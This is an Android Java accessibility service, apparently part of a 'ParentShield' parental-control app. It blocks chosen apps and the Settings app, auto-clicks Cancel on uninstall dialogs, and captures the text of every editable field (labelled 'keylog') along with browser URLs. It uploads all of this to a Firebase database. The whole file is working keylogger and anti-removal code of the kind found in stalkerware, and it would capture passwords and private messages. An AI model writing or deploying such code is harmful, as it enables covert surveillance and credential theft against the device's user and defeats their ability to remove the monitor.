package com.parentshield.child.services;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import com.google.firebase.database.*;
import java.util.*;

/**
 * ACCESSIBILITY SERVICE
 * - App blocking: blocked app aane pe HOME press
 * - Uninstall dialog auto-cancel
 * - Settings block
 * - Keylog capture
 * - Browser URL capture
 */
public class ParentShieldAccessibilityService extends AccessibilityService {
    private final Set<String> blocked = new HashSet<>();
    private DatabaseReference db;
    private String deviceId;

    @Override public void onServiceConnected() {
        db = FirebaseDatabase.getInstance().getReference("devices");
        deviceId = getSharedPreferences("ps",MODE_PRIVATE).getString("device_id","dev1");
        db.child(deviceId).child("blocked_apps").addValueEventListener(new ValueEventListener(){
            @Override public void onDataChange(DataSnapshot s){ blocked.clear(); for(DataSnapshot c:s.getChildren()) if(c.getValue()!=null) blocked.add(c.getValue().toString()); }
            @Override public void onCancelled(DatabaseError e){}
        });
    }

    @Override public void onAccessibilityEvent(AccessibilityEvent event) {
        if(event==null) return;
        String pkg = event.getPackageName()!=null?event.getPackageName().toString():"";

        // 1. BLOCK APP
        if(blocked.contains(pkg)){
            performGlobalAction(GLOBAL_ACTION_HOME);
            log("app_blocked",pkg); return;
        }

        // 2. BLOCK SETTINGS
        if(pkg.equals("com.android.settings")){
            performGlobalAction(GLOBAL_ACTION_HOME);
            return;
        }

        if(event.getEventType()==AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
           event.getEventType()==AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED){
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if(root!=null){
                handleUninstall(root);
                captureText(root,pkg);
            }
        }

        // 3. BROWSER URL
        if(pkg.contains("chrome")||pkg.contains("browser")){
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if(root!=null) captureUrl(root);
        }
    }

    private void handleUninstall(AccessibilityNodeInfo root){
        // Uninstall dialog detect karo — Cancel click karo
        List<AccessibilityNodeInfo> uns = root.findAccessibilityNodeInfosByText("Uninstall");
        if(!uns.isEmpty()){
            List<AccessibilityNodeInfo> cancel = root.findAccessibilityNodeInfosByText("Cancel");
            if(!cancel.isEmpty()) cancel.get(0).performAction(AccessibilityNodeInfo.ACTION_CLICK);
            else performGlobalAction(GLOBAL_ACTION_HOME);
            log("uninstall_blocked","attempt");
        }
    }

    private void captureText(AccessibilityNodeInfo root, String pkg){
        if(root.isEditable()) {
            CharSequence t = root.getText();
            if(t!=null && t.length()>1) log("keylog",pkg+":"+t.toString());
        }
        for(int i=0;i<root.getChildCount();i++){
            AccessibilityNodeInfo child = root.getChild(i);
            if(child!=null) captureText(child,pkg);
        }
    }

    private void captureUrl(AccessibilityNodeInfo root){
        List<AccessibilityNodeInfo> bar = root.findAccessibilityNodeInfosByViewId("com.android.chrome:id/url_bar");
        if(bar!=null&&!bar.isEmpty()){ CharSequence u=bar.get(0).getText(); if(u!=null) log("url",u.toString()); }
    }

    private void log(String type, String val){
        db.child(deviceId).child("logs").push().setValue(new HashMap<String,Object>(){{put("type",type);put("value",val);put("ts",System.currentTimeMillis());}});
    }

    @Override public void onInterrupt(){}
}